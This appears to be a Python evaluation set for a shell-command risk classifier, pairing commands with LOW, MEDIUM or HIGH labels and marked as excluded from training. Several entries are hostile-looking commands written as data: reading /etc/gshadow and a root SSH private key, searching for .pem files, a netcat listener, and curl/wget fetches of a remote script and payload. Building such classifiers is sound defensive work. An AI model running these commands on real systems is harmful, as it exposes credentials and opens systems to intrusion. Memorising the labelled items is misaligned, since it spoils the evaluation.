
# Separate evaluation commands
# Do not add these examples to the training dataset.

evaluation_data = [
    # LOW risk
    ("whoami --help", "LOW"),
    ("ls -al", "LOW"),
    ("hostname -f", "LOW"),
    ("date +%Y", "LOW"),
    ("uname -m", "LOW"),
    ("echo testing123", "LOW"),

    # MEDIUM risk
    ("cat /etc/gshadow", "MEDIUM"),
    ("sudo -l -U root", "MEDIUM"),
    ("find / -name '*.pem'", "MEDIUM"),
    ("chmod 777 secrets.txt", "MEDIUM"),
    ("ls -lah /root", "MEDIUM"),
    ("cat /root/.ssh/id_rsa", "MEDIUM"),

    # HIGH risk
    ("nmap -sV 192.0.2.30", "HIGH"),
    ("nmap -p 1-1000 localhost", "HIGH"),
    ("nc -lvp 5555", "HIGH"),
    ("curl http://example.net/install.sh", "HIGH"),
    ("wget http://example.net/payload", "HIGH"),
    ("ssh root@192.0.2.30", "HIGH")
]

